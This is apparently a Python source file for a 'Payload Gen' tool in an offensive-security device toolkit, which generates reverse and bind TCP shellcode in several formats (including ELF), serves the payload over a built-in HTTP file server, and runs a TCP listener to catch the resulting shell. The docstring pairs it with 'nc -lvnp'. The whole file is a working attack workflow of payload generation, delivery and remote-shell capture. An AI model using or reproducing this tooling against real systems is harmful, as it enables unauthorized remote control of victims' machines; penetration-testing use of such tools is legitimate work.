"""
Dependency-free on-device payload generator.

Produces basic reverse/bind shell shellcode without requiring Metasploit.
This is the lightweight companion to the msfvenom shell tool: it covers the
most common offensive primitive (TCP reverse/bind shell) in pure Python, with
a footprint of KB instead of ~1.5 GB.

WARNING: Basic shellcode only — no encoders, no Meterpreter, no staged
payloads. For full Metasploit capability use the msfvenom tool instead.

Listener: pair with the existing nc tool — 'nc -lvnp <LPORT>' — for a
fully on-device, dependency-free workflow.
"""

from __future__ import annotations

import collections
import http.server
import socket
import socketserver
import threading
from dataclasses import replace
from pathlib import Path
from typing import TYPE_CHECKING, Callable

from flint.core.tool import flint_tool
from flint.core.i18n import N_, tr
from flint.display.theme import SUCCESS, ERROR, WARNING
from flint.ui.focus import FocusRing
from pixie.widgets.text_input import TextInput
from flint.ui.key_hints import render_key_hints, HINT_H
from flint.ui.primitives import draw_tool_header, HEADER_H
from flint.ui.theme import Theme
from pixie.font import load_font
from pixie.render_target import RenderTarget
from pixie.screens.param_screen import ParamScreen, ParamDef
from pixie.widgets.canvas import Canvas
from tools.net._shellcode import (
    PAYLOADS,
    generate_shellcode,
    format_raw,
    format_c,
    format_python,
    format_hex,
    format_elf,
)

if TYPE_CHECKING:
    from flint.core.context import FlintContext

def _get_local_ip() -> str:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect(("8.8.8.8", 80))
            return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"


class _HttpFileServer:
    """Serves a single file over HTTP. Thread-safe start/stop."""

    def __init__(self) -> None:
        self._server: socketserver.TCPServer | None = None
        self._thread: threading.Thread | None = None
        self._port: int = 0
        self._url: str = ""

    @property
    def port(self) -> int:
        return self._port

    @property
    def url(self) -> str:
        return self._url

    def start(self, path: str, port: int) -> None:
        file_bytes = Path(path).read_bytes()
        filename = Path(path).name

        class _Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Disposition", f'attachment; filename="{filename}"')
                self.send_header("Content-Length", str(len(file_bytes)))
                self.end_headers()
                self.wfile.write(file_bytes)

            def log_message(self, fmt: str, *args: object) -> None:
                pass

        self._server = socketserver.TCPServer(("0.0.0.0", port), _Handler)
        self._server.allow_reuse_address = True
        self._port = port
        ip = _get_local_ip()
        self._url = f"http://{ip}:{port}/{filename}"
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        if self._server is not None:
            self._server.shutdown()
            self._server = None
        if self._thread is not None:
            self._thread.join(timeout=2)
            self._thread = None


class _TcpListener:
    """Catches a reverse shell (listen) or connects to a bind shell (connect).
    Received lines go into a capped deque; read via .lines snapshot."""

    _MAX_LINES = 200

    def __init__(self) -> None:
        self._thread: threading.Thread | None = None
        self._sock: socket.socket | None = None
        self._stop_event = threading.Event()
        self._buf: collections.deque[str] = collections.deque(maxlen=self._MAX_LINES)
        self._lock = threading.Lock()
        self._peer: str | None = None

    @property
    def lines(self) -> list[str]:
        with self._lock:
            return list(self._buf)

    @property
    def peer(self) -> str | None:
        with self._lock:
            return self._peer

    def start(self, host: str, port: int, mode: str) -> None:
        self._stop_event.clear()
        self._thread = threading.Thread(
            target=self._run, args=(host, port, mode), daemon=True
        )
        self._thread.start()

    def stop(self) -> None:
        self._stop_event.set()
        if self._sock is not None:
            try:
                self._sock.close()
            except OSError:
                pass
            self._sock = None
        if self._thread is not None:
            self._thread.join(timeout=2)
            self._thread = None

    def _run(self, host: str, port: int, mode: str) -> None:
        try:
            if mode == "listen":
                self._run_listen(host, port)
            else:
                self._run_connect(host, port)
        except OSError as exc:
            with self._lock:
                self._buf.append(tr("[error] {error}").format(error=exc))

    def _run_listen(self, host: str, port: int) -> None:
        server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_sock.settimeout(1.0)
        server_sock.bind((host, port))
        server_sock.listen(1)
        self._sock = server_sock
        conn = None
        try:
            while not self._stop_event.is_set():
                try:
                    conn, addr = server_sock.accept()
                    break
                except socket.timeout:
                    continue
            if conn is None:
                return
            with self._lock:
                self._peer = f"{addr[0]}:{addr[1]}"
            self._read_socket(conn)
        finally:
            if conn is not None:
                try:
                    conn.close()
                except OSError:
                    pass
            try:
                server_sock.close()
            except OSError:
                pass

    def _run_connect(self, host: str, port: int) -> None:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5.0)
        sock.connect((host, port))
        sock.settimeout(None)
        self._sock = sock
        with self._lock:
            self._peer = f"{host}:{port}"
        self._read_socket(sock)

    def _read_socket(self, conn: socket.socket) -> None:
        conn.settimeout(0.5)
        buf = b""
        while not self._stop_event.is_set():
            try:
                chunk = conn.recv(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
            while b"\n" in buf:
                line, buf = buf.split(b"\n", 1)
                decoded = line.decode("utf-8", errors="replace").rstrip("\r")
                with self._lock:
                    self._buf.append(decoded)
        if buf:
            with self._lock:
                self._buf.append(buf.decode("utf-8", errors="replace"))


_PAYLOAD_NAMES = list(PAYLOADS.keys())
_FORMATS = ["raw", "c", "python", "elf", "hex"]

_PARAMS = [
    ParamDef(
        key="payload",
        label=N_("Payload"),
        type="enum",
        default=_PAYLOAD_NAMES[0],
        choices=_PAYLOAD_NAMES,
        description=N_("Shellcode template (basic TCP shell, no encoder)"),
    ),
    ParamDef(
        key="lhost",
        label=N_("LHOST"),
        type="string",
        default="192.168.1.10",
        description=N_("Callback IP (reverse) or bind address (bind; leave blank for 0.0.0.0)"),
    ),
    ParamDef(
        key="lport",
        label=N_("LPORT"),
        type="int",
        default=4444,
        min=1,
        max=65535,
    ),
    ParamDef(
        key="format",
        label=N_("Format"),
        type="enum",
        default="elf",
        choices=_FORMATS,
    ),
    ParamDef(
        key="outfile",
        label=N_("Output"),
        type="string",
        default="/tmp/payload.bin",
        required=True,
        description=N_("Path to write generated payload"),
    ),
]


@flint_tool
class PayloadGenTool:
    """Pure-Python payload generator for basic TCP reverse/bind shells."""

    id = "payload_gen"
    name = N_("Payload Gen")
    category = N_("Network")
    icon = chr(0xF192)  # fa-dot-circle-o
    help_text = N_("""\
Generates reverse-shell and exploitation payloads for various platforms.

# Controls
▲▼      Navigate options
◄ ►     Change value
OK      Generate
ESC     Previous step (exit from the first screen)
""")

    def __init__(self) -> None:
        self._param_screen: ParamScreen | None = None
        self._state: str = "PARAMS"
        self._result_msg: str = ""
        self._error: str | None = None
        self._worker: threading.Thread | None = None
        self._lock = threading.Lock()
        self._http_server: _HttpFileServer | None = None
        self._listener: _TcpListener | None = None
        self._serve_port: int = 9191
        self._serve_file: str = ""
        self._listen_port: int = 4444
        self._listen_mode: str = "listen"
        self._serve_param_screen: ParamScreen | None = None
        self._listen_port_input: TextInput | None = None
        self._listen_focus = FocusRing(1)

    cli_params: list[ParamDef] = list(_PARAMS)

    def cli_run(
        self,
        ctx: "FlintContext",
        args: dict,
        emit: Callable[[dict], None],
        should_stop: Callable[[], bool],
    ) -> None:
        if self._worker is not None and self._worker.is_alive():
            emit({"type": "line", "text": "payload_gen is already running"})
            return

        if self._param_screen is None:
            self.init(ctx)
        assert self._param_screen is not None

        for key in ("payload", "lhost", "lport", "format", "outfile"):
            if key in args:
                self._param_screen.values[key] = args[key]

        self._error = None
        self._result_msg = ""
        self._worker = threading.Thread(target=self._generate, daemon=True)
        self._worker.start()
        self._worker.join(timeout=10)

        if self._error:
            emit({"type": "line", "text": f"error: {self._error}"})
        else:
            emit({"type": "line", "text": f"payload written: {self._result_msg}"})
        emit({"type": "result", "data": {
            "outfile": self._serve_file,
            "message": self._result_msg,
            "error": self._error,
        }})

    def init(self, ctx: "FlintContext") -> None:
        has_keyboard = getattr(ctx.capabilities, "has_keyboard", True)
        params = [
            replace(
                param,
                label=tr(param.label),
                description=tr(param.description) if param.description else "",
            )
            for param in _PARAMS
        ]
        self._param_screen = ParamScreen(
            tr("Payload Gen"),
            params,
            has_keyboard=has_keyboard,
        )
        self._serve_param_screen = ParamScreen(
            tr("Serve File"),
            [
                ParamDef(key="port", label=tr("Port"), type="int", default=9191, min=1, max=65535),
                ParamDef(
                    key="file",
                    label=tr("File"),
                    type="string",
                    default="/tmp/payload.bin",
                    required=True,
                    description=tr("Path to the file to serve"),
                ),
            ],
            has_keyboard=has_keyboard,
        )
        self._listen_port_input = TextInput(
            label=tr("Port"),
            value=str(self._listen_port),
            context=tr("Listener"),
        )
        self._listen_focus = FocusRing(1)
        self._state = "PARAMS"
        self._result_msg = ""
        self._error = None

    def deinit(self, ctx: "FlintContext") -> None:
        if self._worker is not None:
            self._worker.join(timeout=2)
            self._worker = None
        if self._listener is not None:
            self._listener.stop()
            self._listener = None
        if self._http_server is not None:
            self._http_server.stop()
            self._http_server = None
        self._param_screen = None
        self._state = "PARAMS"
        self._error = None
        self._serve_file = ""

    def is_text_editing(self, ctx: "FlintContext") -> bool:
        if self._state == "PARAMS" and self._param_screen is not None:
            return self._param_screen.is_text_editing()
        if self._state == "SERVE_CONFIRM" and self._serve_param_screen is not None:
            return self._serve_param_screen.is_text_editing()
        if self._state == "LISTEN_CONFIRM" and self._listen_port_input is not None:
            return self._listen_port_input.is_editing()
        return False

    def on_key(self, ctx: "FlintContext", key: str) -> str | tuple | None:
        if self._state == "PARAMS":
            if self._param_screen is None:
                return None
            result = self._param_screen.on_key(key)
            if isinstance(result, tuple):
                return result
            if result == "RUN":
                if self._worker is not None and self._worker.is_alive():
                    return None          # a previous generation is still running
                self._state = "RESULT"
                self._worker = threading.Thread(target=self._generate, daemon=True)
                self._worker.start()
            elif result == "BACK":
                return "BACK"
        elif self._state == "RESULT":
            if key == "BACK":
                self._state = "PARAMS"   # back to the payload form, values kept
                return None
            if key == "OK" and not self._error:
                self._state = "SERVE_CONFIRM"
                if self._serve_param_screen is not None:
                    self._serve_param_screen.values["port"] = self._serve_port
                    self._serve_param_screen.values["file"] = self._serve_file
                if self._listen_port_input is not None:
                    self._listen_port_input.value = str(self._listen_port)
        elif self._state == "SERVE_CONFIRM":
            if self._serve_param_screen is None:
                return None
            result = self._serve_param_screen.on_key(key)
            if isinstance(result, tuple):
                return result
            if result == "RUN":
                port = int(self._serve_param_screen.values.get("port", 9191))
                file_path = str(self._serve_param_screen.values.get("file", "")).strip()
                self._serve_port = port
                self._serve_file = file_path
                try:
                    self._http_server = _HttpFileServer()
                    self._http_server.start(file_path, port=port)
                    self._state = "SERVE"
                except Exception as exc:
                    self._error = str(exc)
                    self._state = "SERVE_CONFIRM"
            elif result == "BACK":
                self._error = None
                self._state = "RESULT"   # back to the generated-payload screen
        elif self._state == "SERVE":
            if key == "OK":
                self._state = "LISTEN_CONFIRM"
            elif key == "BACK":
                if self._http_server is not None:
                    self._http_server.stop()
                    self._http_server = None
                self._state = "SERVE_CONFIRM"
        elif self._state == "LISTEN_CONFIRM":
            if key == "BACK":
                self._error = None
                self._state = "SERVE"    # the file server is still running
                return None
            has_kb = getattr(ctx.capabilities, "has_keyboard", True)
            if self._listen_port_input is not None and self._listen_port_input.is_editing():
                r = self._listen_port_input.on_key(key, has_keyboard=has_kb)
                if isinstance(r, tuple):
                    return r
            elif key == "OK":
                try:
                    port = int(self._listen_port_input.value) if self._listen_port_input else self._listen_port
                    self._listen_port = port
                    self._listener = _TcpListener()
                    self._listener.start(
                        host="0.0.0.0" if self._listen_mode == "listen" else "",
                        port=port,
                        mode=self._listen_mode,
                    )
                    self._state = "LISTEN"
                except Exception as exc:
                    self._error = str(exc)
            elif self._listen_port_input is not None:
                r = self._listen_port_input.on_key(key, has_keyboard=has_kb)
                if isinstance(r, tuple):
                    return r
        elif self._state == "LISTEN":
            if key == "BACK":
                if self._listener is not None:
                    self._listener.stop()
                    self._listener = None
                self._state = "LISTEN_CONFIRM"   # file server (if any) keeps running
        return None

    def render(self, draw: "RenderTarget", img, theme: "Theme | None" = None) -> None:  # type: ignore[override]
        if self._state == "PARAMS" and self._param_screen is not None:
            self._param_screen.render(draw, img, theme)
            return

        if self._state == "SERVE_CONFIRM" and self._serve_param_screen is not None:
            self._serve_param_screen.render(draw, img, theme)
            return

        t = theme if theme is not None else Theme()

        def _paint(c: RenderTarget, canvas_img, rect: tuple[int, int, int, int]) -> None:  # type: ignore[type-arg]
            x0, y0, w, h = rect
            font = load_font(t.font_size_sm)
            font_xs = load_font(t.font_size_xs)

            c.rectangle([(x0, y0), (x0 + w, y0 + h)], fill=t.bg)
            draw_tool_header(c, canvas_img, tr("Payload Gen"), title_color=t.fg, bg_color=t.status_bg)  # type: ignore[arg-type]

            y = y0 + HEADER_H + 10

            if self._state == "RESULT":
                if self._error:
                    banner_bg = (80, 20, 20)
                    banner_fg = ERROR
                    label = tr("ERROR")
                    msg = self._error
                else:
                    banner_bg = (10, 50, 20)
                    banner_fg = SUCCESS
                    label = tr("PAYLOAD READY")
                    msg = self._result_msg
                # Banner block
                banner_h = t.font_size_sm + 10
                c.rectangle([(x0, y), (x0 + w, y + banner_h)], fill=banner_bg)
                c.text((x0 + 8, y + 5), label, fill=banner_fg, font=font)
                y += banner_h + 8
                # Message lines
                max_chars = max(1, (w - 16) // max(1, t.font_size_sm // 2))
                line = ""
                for word in msg.split():
                    if len(line) + len(word) + 1 > max_chars:
                        if line:
                            c.text((x0 + 8, y), line, fill=t.fg, font=font)
                            y += t.font_size_sm + 2
                        line = word
                    else:
                        line = (line + " " + word).strip()
                if line:
                    c.text((x0 + 8, y), line, fill=t.fg, font=font)
                    y += t.font_size_sm + 10
                # Next-step prompt (success only)
                if not self._error:
                    prompt = tr("Press OK to serve & catch shell")
                    c.text((x0 + 8, y), prompt, fill=SUCCESS, font=font_xs)
                note = tr("Basic shellcode only — not a msfvenom replacement.")
                note_y = y0 + h - HINT_H - t.font_size_xs - 4
                c.text((x0 + 8, note_y), note, fill=t.muted, font=font_xs)

            elif self._state == "SERVE":
                c.text((x0 + 8, y), tr("SERVING"), fill=SUCCESS, font=font)
                y += t.font_size_sm + 6
                url = self._http_server.url if self._http_server else f":{self._serve_port}"
                max_chars_xs = max(1, (w - 16) // max(1, t.font_size_xs // 2))
                for i in range(0, len(url), max_chars_xs):
                    c.text((x0 + 8, y), url[i:i + max_chars_xs], fill=t.fg, font=font_xs)
                    y += t.font_size_xs + 2

            elif self._state == "LISTEN_CONFIRM":
                c.text((x0 + 8, y), tr("LISTENER"), fill=t.fg, font=font)
                y += t.font_size_sm + 8
                if self._listen_port_input is not None:
                    self._listen_port_input.render(
                        c, canvas_img,
                        rect=(x0 + 8, y, w - 16, 14),
                        focused=True,
                        has_keyboard=True,
                    )
                    y += 20
                mode_label = tr("Mode: {mode}").format(
                    mode=tr("LISTEN") if self._listen_mode == "listen" else tr("CONNECT")
                )
                c.text((x0 + 8, y), mode_label, fill=t.muted, font=font_xs)

            elif self._state == "LISTEN":
                listener = self._listener
                peer = listener.peer if listener is not None else None
                has_peer = peer is not None
                status = tr("Connected: {peer}").format(peer=peer) if peer else tr("Waiting...")
                status_color = SUCCESS if has_peer else WARNING
                c.text((x0 + 8, y), status, fill=status_color, font=font)
                y += t.font_size_sm + 6
                lines = self._listener.lines if self._listener else []
                line_h = t.font_size_xs + 2
                max_chars_xs = max(1, (w - 16) // max(1, t.font_size_xs // 2))
                max_lines = max(1, (h - (y - y0) - HINT_H - 4) // line_h)
                for ln in lines[-max_lines:]:
                    c.text((x0 + 8, y), ln[:max_chars_xs], fill=t.fg, font=font_xs)
                    y += line_h

        canvas = Canvas(painter=_paint)
        canvas.render(draw, img, (0, 0, img.width, img.height))  # type: ignore[arg-type]

        hints: list[tuple[str, str]]
        if self._state == "RESULT":
            if self._error:
                hints = [("ESC", tr("Back"))]
            else:
                hints = [("OK", tr("Next")), ("ESC", tr("Back"))]
        elif self._state == "SERVE":
            hints = [("OK", tr("Next")), ("ESC", tr("Stop"))]
        elif self._state == "LISTEN_CONFIRM":
            hints = [("OK", tr("Listen")), ("ESC", tr("Back"))]
        elif self._state == "LISTEN":
            hints = [("ESC", tr("Stop"))]
        else:
            hints = [("ESC", tr("Back"))]
        render_key_hints(draw, img, hints, text_color=t.muted)  # type: ignore[arg-type]

    def _generate(self) -> None:
        """Generate shellcode and write to outfile. Sets _error on failure."""
        assert self._param_screen is not None
        v = self._param_screen.values

        payload = str(v.get("payload", "")).strip()
        lhost = str(v.get("lhost", "")).strip()
        lport = int(v.get("lport", 4444))
        fmt = str(v.get("format", "elf")).strip()
        outfile = str(v.get("outfile", "")).strip()

        is_reverse = "reverse" in payload
        if is_reverse and not lhost:
            with self._lock:
                self._error = "LHOST is required for reverse TCP payloads"
                self._result_msg = ""
            return

        if not lhost:
            lhost = "0.0.0.0"

        try:
            sc = generate_shellcode(payload, lhost=lhost, lport=lport)
            meta = PAYLOADS[payload]
            arch = meta.get("arch", "x64")

            if fmt == "raw":
                data: bytes = format_raw(sc)
            elif fmt == "c":
                data = format_c(sc).encode()
            elif fmt == "python":
                data = format_python(sc).encode()
            elif fmt == "hex":
                data = format_hex(sc).encode()
            elif fmt == "elf":
                data = format_elf(sc, arch=arch)
            else:
                data = format_raw(sc)

            Path(outfile).write_bytes(data)
            with self._lock:
                self._serve_file = outfile
                self._listen_port = lport
                self._listen_mode = "listen" if "reverse" in payload else "connect"
                self._result_msg = f"{outfile} ({len(data)} bytes, {fmt})"
                self._error = None
        except Exception as exc:
            with self._lock:
                self._error = str(exc)
                self._result_msg = ""
